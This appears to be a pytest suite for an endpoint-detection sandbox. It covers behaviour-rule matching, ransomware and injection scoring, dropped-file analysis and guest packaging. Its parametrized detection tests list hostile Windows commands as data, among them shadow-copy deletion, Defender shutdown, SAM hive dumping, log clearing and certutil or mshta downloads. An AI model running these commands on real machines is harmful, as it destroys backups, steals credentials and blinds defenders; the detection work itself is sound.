"""Sandbox scoring: who did what, ransomware, injection, and the guest update."""
from __future__ import annotations

import io
import json
import socket
import sys
import time
import zipfile
from pathlib import Path

import pytest

pytest.importorskip("yaml")
REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO))

from edr.attribution import FileMap, ProcessMap  # noqa: E402
from edr.behaviour import matches  # noqa: E402
from edr.config import load_config  # noqa: E402
from edr.decoys import DECOYS, decoy_of  # noqa: E402
from edr.events import EventChain  # noqa: E402
from edr.host import findings, guest_prep, orchestrator, static_analyzer  # noqa: E402
from edr.host.gateway import Gateway  # noqa: E402
from edr.protocol import recv_frame, send_frame  # noqa: E402
from edr.scoring import score_dynamic_events  # noqa: E402

HOME = "\\Device\\HarddiskVolume1\\Users\\u\\"


def start(pid, name, ppid=1, command=""):
    return {"sensor": "process", "type": "process_start", "pid": pid,
            "data": {"pid": pid, "ppid": ppid, "name": name, "cmdline": command}}


def etw(pid, event_id, provider="Microsoft-Windows-Kernel-File", **data):
    return {"sensor": "etw", "type": "etw_event", "pid": pid,
            "data": {"provider": provider, "event_id": event_id, **data}}


def thread(source, target):
    return etw(source, 3, "Microsoft-Windows-Kernel-Process", ProcessID=str(target))


def dropped(path, change="created", sha256="d" * 64):
    return {"sensor": "persistence", "type": "file_dropped",
            "data": {"path": path, "change": change, "sha256": sha256}}


BASE = [start(10, "evil.exe"), start(20, "updater.exe"), etw(20, 30, FileName="\\x\\y")]
DONE = {"sensor": "agent", "type": "agent_stopped", "data": {}}


def score(tmp_path, *events, **kw):
    path = tmp_path / "events.jsonl"
    path.write_text("".join(json.dumps(e) + "\n" for e in [*BASE, *events, DONE]), encoding="utf-8")
    result = score_dynamic_events(path, sample_name="evil.exe", **kw)
    return result, {s["rule"]: s for s in result["signals"]}


def test_the_agent_has_the_same_rules():
    assert (REPO / "edr/behaviour.py").read_bytes() == (REPO / "agent/behaviour.py").read_bytes()


@pytest.mark.parametrize("command, rule", [
    ("vssadmin.exe Delete Shadows /all", "backup_deletion"),
    ("wmic shadowcopy delete", "backup_deletion"),
    ("bcdedit /set {default} recoveryenabled No", "backup_deletion"),
    ("netsh advfirewall set allprofiles state off", "security_disabled"),
    ("sc stop WinDefend", "security_disabled"),
    ("reg save HKLM\\SAM sam.hive", "password_theft"),
    ("wevtutil cl Security", "log_clearing"),
    ("powershell.exe -nop -enc SQBFAFgA", "powershell_encoded"),
    ("certutil.exe -f -urlcache http://x/a.txt a.txt", "script_download"),
    ("mshta http://x/a.hta", "remote_script_host"),
    ('rundll32.exe "C:\\Users\\u\\AppData\\Local\\Temp\\a.dll",Start', "library_from_user_folder"),
    ("net user bob pw /add", "account_added"),
    ("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v a /d b", "autostart_command"),
    ("wscript.exe //B a.vbs", "hidden_script"),
])
def test_rules_match(command, rule):
    assert rule in {r.name for r in matches(command)}


@pytest.mark.parametrize("command", [
    "", None, "C:\\Windows\\system32\\svchost.exe -k netsvcs -p",
    "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL",
    "powershell.exe -ExecutionPolicy Bypass -File C:\\tools\\build.ps1",
    "powershell -Command Get-ChildItem", "net use Z: \\\\server\\share", "net user",
    "vssadmin list shadows", "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "wevtutil qe Security", "msiexec /i C:\\a.msi", "netsh advfirewall show allprofiles state",
    "schtasks /query", "sc query WinDefend",
])
def test_ordinary_commands_do_not_match(command):
    assert matches(command) == []


def test_files_of_other_programs_do_not_score(tmp_path):
    path = "C:\\Users\\u\\AppData\\Local\\new.bin"
    result, signals = score(tmp_path, etw(20, 30, FileName=HOME + "AppData\\Local\\new.bin"),
                            dropped(path))
    assert result["score"] == 0 and result["coverage"]["changes_by_other_programs"] == [path]
    result, signals = score(tmp_path, etw(10, 30, FileName=HOME + "AppData\\Local\\new.bin"),
                            dropped(path))
    assert signals["file_dropped"]["points"] == 10
    assert signals["file_dropped"]["evidence"][0]["by"] == "sample"
    result, signals = score(tmp_path, dropped(path))        # nobody was seen writing it
    assert signals["file_dropped"]["points"] == 5


def test_startup_entry_names_the_sample(tmp_path):
    def change(value):
        return {"sensor": "persistence", "type": "persistence_change",
                "data": {"key": "HKCU\\...\\Run::a", "change": "added", "new": value}}
    drop = etw(10, 30, FileName=HOME + "AppData\\Roaming\\helper.exe")
    for value, points in (("C:\\x\\evil.exe", 25),
                          ("c:\\users\\u\\appdata\\roaming\\HELPER.exe -s", 25),
                          ("C:\\Program Files\\Other\\o.exe", 10)):
        assert score(tmp_path, drop, change(value))[1]["persistence_change"]["points"] == points


def test_commands_of_other_programs_do_not_score(tmp_path):
    command = "wevtutil cl Security"
    assert score(tmp_path, start(30, "cmd.exe", 20, command))[0]["score"] == 0
    result, signals = score(tmp_path, start(30, "cmd.exe", 10, command),
                            start(31, "wevtutil.exe", 30, command))
    assert signals["log_clearing"]["points"] == 30 and result["score"] == 30    # once, not per process


def test_ransomware_by_bait(tmp_path):
    events = [dropped(f"C:\\Users\\u\\{name}", "modified") for name in DECOYS[:2]]
    assert "ransomware" not in score(tmp_path, *events)[1]
    events.append(etw(999, 27, FilePath=HOME + DECOYS[2] + ".locked"))
    result, signals = score(tmp_path, *events)
    assert signals["ransomware"]["count"] == 3 and result["label"] == "high"


def test_ransomware_by_mass_renaming(tmp_path):
    def renames(pid, folder, count):
        return [etw(pid, 27, FilePath=f"{HOME}{folder}\\f{i}.docx.enc") for i in range(count)]
    assert "ransomware" in score(tmp_path, *renames(10, "Documents", 10))[1]
    assert "ransomware" not in score(tmp_path, *renames(20, "Documents", 10))[1]
    assert "ransomware" not in score(tmp_path, *renames(10, "AppData\\Local\\App", 50))[1]
    notes = [etw(10, 30, FileName=f"{HOME}{f}\\README.txt") for f in ("a", "b", "c")]
    assert "ransom_note" in score(tmp_path, *notes)[1]


def test_bait_names():
    assert decoy_of("C:\\Users\\u\\Documents\\Budget 2025.xlsx") == "Documents\\Budget 2025.xlsx"
    assert decoy_of("\\Users\\u\\Documents\\budget 2025.xlsx.id-7.locked")
    assert decoy_of("C:\\Users\\u\\Documents\\Budget 2025.xlsx2\\a") is None
    assert decoy_of("C:\\Users\\u\\Documents\\Other.xlsx") is None and decoy_of(None) is None


def test_injection(tmp_path):
    child = start(11, "child.exe", 10)
    quiet = [child, thread(10, 11), thread(20, 5), thread(10, 4), thread(10, 10)]
    assert "code_injection" not in score(tmp_path, *quiet)[1]
    # What the victim does afterwards counts as the sample's doing, children included.
    result, signals = score(tmp_path, start(40, "explorer.exe"), thread(10, 40),
                            start(41, "cmd.exe", 40, "wevtutil cl Security"))
    assert signals["code_injection"]["evidence"] == ["evil.exe (10) into explorer.exe (40)"]
    assert "log_clearing" in signals


def test_dropped_malware(tmp_path):
    found = [{"path": "C:\\a.exe", "verdict": "malicious", "score": 97}, {"verdict": "benign"}]
    assert score(tmp_path, dropped=found)[1]["dropped_malware"]["count"] == 1
    assert score(tmp_path, dropped=found[1:])[0]["score"] == 0


def test_without_file_events_nothing_is_called_unknown():
    files = FileMap([start(10, "evil.exe")])
    assert files.owner("C:\\a", {10}) is None
    assert ProcessMap([start(10, "evil.exe")], "evil.exe").sample_pids == {10}


def test_dropped_programs_are_analysed(tmp_path, monkeypatch):
    run, results = tmp_path / "run", tmp_path / "run" / "results"
    (run / "artifacts").mkdir(parents=True)
    results.mkdir()
    bodies = {"1" * 64: b"MZ a", "2" * 64: b"text", "3" * 64: b"MZ other", "4" * 64: b"MZ itself"}
    events = [*BASE, etw(20, 30, FileName=HOME + "3.exe")]
    for sha, body in bodies.items():
        (run / "artifacts" / f"{sha[:12]}_{sha[0]}.exe").write_bytes(body)
        events.append(dropped(f"C:\\Users\\u\\{sha[0]}.exe", sha256=sha))
    (run / "events.jsonl").write_text("".join(json.dumps(e) + "\n" for e in events), encoding="utf-8")
    seen = []

    def analyze(path, cfg):
        seen.append((path.name, cfg["pipeline"], cfg["capa"]))
        return {"status": "complete", "score": 99, "verdict": "malicious", "signature": None}
    monkeypatch.setattr(orchestrator, "analyze", analyze)
    cfg = {"static_analysis": {"enabled": True, "mode": "cli", "dropped_files": 5, "capa": True}}
    found = orchestrator._analyse_dropped(cfg, run, results, "evil.exe", "4" * 64)
    assert seen == [("111111111111_1.exe", "edr_dropped", False)]
    assert found[0]["verdict"] == "malicious" and (results / "dropped_files.json").is_file()
    cfg["static_analysis"]["dropped_files"] = 0
    assert orchestrator._analyse_dropped(cfg, run, results, "evil.exe", "4" * 64) == []


# --- clicking and the guest update ------------------------------------------

def test_clicking(monkeypatch):
    monkeypatch.setattr(orchestrator, "CLICK_FIRST", 0)
    monkeypatch.setattr(orchestrator, "CLICK_EVERY", 0)

    class Vm:
        def __init__(self):
            self.keys = []

        def press_keys(self, codes):
            self.keys.append(codes)
            if len(self.keys) == 3:
                raise RuntimeError("VM went away")
    assert orchestrator._observe(Vm(), 4, True) == (2, "VM went away")
    for codes in orchestrator.CLICKS:               # every key that goes down comes up again
        values = [int(code, 16) for code in codes.split()]
        assert sorted(v | 0x80 for v in values if v < 0x80) == sorted(v for v in values if v >= 0x80)
    vm = Vm()
    assert orchestrator._observe(vm, 1, False) == (0, None) and vm.keys == []


def test_guest_archive_holds_the_sensors_and_no_secrets():
    cfg = load_config(str(REPO / "edr" / "config.yaml"))
    archive = zipfile.ZipFile(io.BytesIO(guest_prep.build_archive(cfg)))
    names = set(archive.namelist())
    assert {"app/edr/guest/agent.py", "app/edr/guest/etw_collector.py", "app/edr/shipper.py",
            "bait/Documents/Budget 2025.xlsx"} <= names
    assert not any("/host/" in n or "keys" in n for n in names)
    text = archive.read("app/edr/config.yaml").decode()
    assert "remote_only_ids" in text and "guest_user" not in text and "private_key" not in text
    # The sensors import nothing that is not in the archive.
    for name in names:
        if name.endswith(".py"):
            assert "import attribution" not in archive.read(name).decode()


def test_new_sensors_start_a_new_record(tmp_path):
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    gateway = Gateway({"listen_host": "127.0.0.1", "port": port}, tmp_path, "r", tmp_path / "r")
    gateway.start()

    def connect(resume=None):
        sock = socket.create_connection(("127.0.0.1", port), timeout=5)
        send_frame(sock, {"kind": "hello", "agent_id": "a", "resume_run_id": resume})
        return sock, recv_frame(sock)

    def report(sock, *kinds):
        sent = []
        chain = EventChain("r", sent.append)
        for kind in kinds:
            chain.emit("agent", kind, {})
        send_frame(sock, {"kind": "events", "run_id": "r", "events": sent})
        recv_frame(sock)

    def recorded():
        return [json.loads(line)["type"] for line in
                (tmp_path / "r" / "events.jsonl").read_text(encoding="utf-8").splitlines()]
    try:
        old, _ = connect()
        report(old, "old", "heartbeat")
        gateway.replace_agent()
        with pytest.raises(OSError):
            connect(resume="r")                     # the old sensors may not come back
        gateway.agent_replaced()
        new, reply = connect()                      # seconds after the script has ended
        assert reply["ack"] == 0 and not gateway.wait_sensors_ready(0.1)
        report(new, "new", "heartbeat")
        assert recorded() == ["new", "heartbeat"] and gateway.wait_sensors_ready(1)
        # Killed by the sample: what was recorded stays, and the operator is told.
        # A failed update that never reached the sensors: the connection is still good.
        gateway.replace_agent()
        gateway.agent_replaced(failed=True)
        assert gateway.wait_for_agent(0.1)
        again, _ = connect()
        report(again, "after")
        assert recorded() == ["new", "heartbeat", "after"]
        assert "agent_restarted" in (tmp_path / "r" / "alerts.jsonl").read_text(encoding="utf-8")
    finally:
        gateway.stop()


# --- static findings --------------------------------------------------------

def test_findings(tmp_path):
    def put(kind, value):
        (tmp_path / kind).mkdir()
        (tmp_path / kind / "x.json").write_text(json.dumps(value), encoding="utf-8")
    rule = {"quality": "community", "rule_set": "s", "tags": ""}
    put("extraction", {"yara": {"scan_ok": True, "rule_files_loaded": 9, "matches": [
        {**rule, "identifier": "IsPE64"}, {**rule, "identifier": "Anything", "tags": "PEiD"},
        {**rule, "identifier": "keylogger"}, {**rule, "identifier": "Family_X", "quality": "curated"},
        {**rule, "identifier": "UPX_290"}, {**rule, "identifier": "upx_3"}]}})
    put("capa", {"status": "ok", "capabilities": [
        {"name": "inject thread", "namespace": "host-interaction/process",
         "attack": [{"id": "T1055", "technique": "Process Injection"}]},
        {"name": "limit", "namespace": "internal/limitation/static"}, {"name": "l", "library": True}]})
    put("ioc", {"urls": ["http://evil.example/a", "http://www.w3.org/x"], "domains": [],
                "ips": ["1.0.0.0", "10.0.0.5", "8.8.8.8"]})
    put("malapi", [{"function": "WriteProcessMemory", "data": {"attacks": ["Injection"]}},
                   {"function": "Sleep", "data": {"attacks": ["Evasion"]}}])
    found = findings.summarise(tmp_path)
    assert [m["name"] for m in found["yara"]["matches"]] == ["Family_X", "keylogger", "UPX"]
    assert found["yara"]["other"] == 2
    assert [c["name"] for c in found["capa"]["capabilities"]] == ["inject thread"]
    assert found["capa"]["attack"] == ["T1055 Process Injection"] and found["capa"]["packed"]
    assert found["network"] == {"urls": ["http://evil.example/a"], "domains": [], "ips": ["8.8.8.8"]}
    assert found["apis"] == [{"kind": "Injection", "functions": ["WriteProcessMemory"], "count": 1}]
    empty = findings.summarise(tmp_path / "nothing")
    assert empty["yara"]["checked"] is empty["capa"]["checked"] is False


def test_capa_running_out_of_time_keeps_the_rest(tmp_path, monkeypatch):
    def cli(_path, cfg):
        if cfg["pipeline"] == "edr_capa":
            raise static_analyzer.StaticAnalysisError("static analysis timed out after 1s")
        (tmp_path / "out").mkdir()
        return {"status": "complete", "score": 5, "artifacts_dir": str(tmp_path / "out")}
    monkeypatch.setattr(static_analyzer, "analyze_sample_cli", cli)
    monkeypatch.setattr(static_analyzer, "check_signature", lambda _p: None)
    result = static_analyzer.analyze("x", {"mode": "cli", "capa": True, "pipeline": "p"})
    assert result["score"] == 5 and "time limit" in result["findings"]["capa"]["error"]


def test_a_time_out_ends_the_children_too(tmp_path):
    marker = tmp_path / "alive"
    child = f"import time,pathlib\ntime.sleep(3)\npathlib.Path({str(marker)!r}).write_text('x')"
    parent = f"import subprocess,sys; subprocess.run([sys.executable, '-c', {child!r}])"
    with pytest.raises(static_analyzer.subprocess.TimeoutExpired):
        static_analyzer._run([sys.executable, "-c", parent], None, 1)
    time.sleep(3)
    assert sys.platform != "win32" or not marker.exists()


def test_a_vm_on_a_missing_drive_is_explained(tmp_path):
    from edr.host.vm_manager import missing_vm
    free = next(c for c in "ZYXWVUTSRQ" if not Path(f"{c}:\\").exists())
    register = tmp_path / "VirtualBox.xml"
    register.write_text(f'<MachineEntry uuid="{{1}}" src="{free}:\\\\a\\other.vbox"/>'
                        f'<MachineEntry uuid="{{2}}" src="{free}:\\s\\sandbox.vbox"/>', encoding="utf-8")
    gone = '"TestingVM" {1}\n"<inaccessible>" {2}\n'
    assert missing_vm('"sandbox" {2}\n' + gone, "sandbox", register) is None
    if sys.platform == "win32":
        assert f"drive {free}:" in missing_vm(gone, "sandbox", register)
    assert "cannot open" in missing_vm(gone, "unknown", register)
    assert "no VM called" in missing_vm('"TestingVM" {1}\n', "sandbox", register)
